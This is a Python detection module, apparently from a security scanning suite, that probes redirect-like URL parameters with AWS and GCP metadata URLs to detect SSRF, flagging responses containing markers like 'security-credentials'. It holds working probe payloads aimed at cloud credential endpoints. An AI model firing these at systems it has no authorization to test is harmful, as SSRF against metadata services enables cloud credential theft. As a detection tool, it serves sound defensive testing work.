"""poc/ssrf_cloud_metadata -- detect SSRF to cloud metadata endpoints.

Tests redirect-like parameters by asking the target to fetch the well-known
cloud metadata hosts (AWS 169.254.169.254, GCP metadata.google.internal). A
finding is raised only when the *response body* contains metadata indicators,
proving the server fetched them. No credentials are read or exfiltrated -- the
module only detects that the fetch happened.
"""
from __future__ import annotations

from urllib.parse import urlsplit, urlunsplit, parse_qs, urlencode

from modules.modkit.base import Module, ModuleMeta, ModuleResult, Option

METADATA_URLS = (
    "http://169.254.169.254/latest/meta-data/",
    "http://metadata.google.internal/computeMetadata/v1/",
)
PARAMS = ("url", "redirect", "next", "return", "returnUrl", "callback", "uri", "path", "dest")
INDICATORS = ("ami-id", "instance-id", "service-accounts", "iam/", "computeMetadata", "security-credentials")


class SsrfCloudMetadata(Module):
    META = ModuleMeta(
        id="poc/ssrf_cloud_metadata",
        name="SSRF to cloud metadata (detection)",
        description="Probe redirect-like params with cloud metadata URLs; flags only "
        "when the response contains metadata indicators. No data is exfiltrated.",
        kind="poc",
        references=["CWE-918", "OWASP-WSTG-INPV-19"],
        severity="high",
        options=[Option("URL", required=True, kind="url", description="Target URL")],
        authors=["recon-suite"],
    )

    async def run(self, ctx: "ModuleContext") -> ModuleResult:  # type: ignore[name-defined]
        base = ctx.opt("URL")
        parts = urlsplit(base)
        hits = []
        for meta_url in METADATA_URLS:
            for param in PARAMS:
                q = parse_qs(parts.query, keep_blank_values=True)
                q[param] = [meta_url]
                test_url = urlunsplit((parts.scheme, parts.netloc, parts.path, urlencode(q, doseq=True), ""))
                try:
                    resp = await ctx.http.get(test_url)
                except Exception as exc:  # noqa: BLE001
                    ctx.logger.info("ssrf probe failed (%s): %r", param, exc)
                    continue
                body = resp.text or ""
                matched = [ind for ind in INDICATORS if ind in body]
                if matched:
                    hits.append({
                        "param": param, "metadata_url": meta_url,
                        "indicators": matched, "status": resp.status_code,
                    })

        evidence = {"metadata_urls": list(METADATA_URLS), "params_tested": list(PARAMS), "hits": hits}
        if hits:
            findings = [{
                "source": "modkit", "target": base,
                "title": f"SSRF to cloud metadata via '{h['param']}'",
                "severity": "high",
                "evidence": f"{h['param']} -> {h['metadata_url']}; indicators: {', '.join(h['indicators'])}",
                "payload": h["metadata_url"],
            } for h in hits]
            return ModuleResult(
                status="vulnerable",
                summary="SSRF to cloud metadata detected via: "
                + ", ".join(sorted({h["param"] for h in hits})),
                evidence=evidence,
                findings=findings,
            )
        return ModuleResult(
            status="not_vulnerable",
            summary="No metadata indicators in any probe response",
            evidence=evidence,
        )
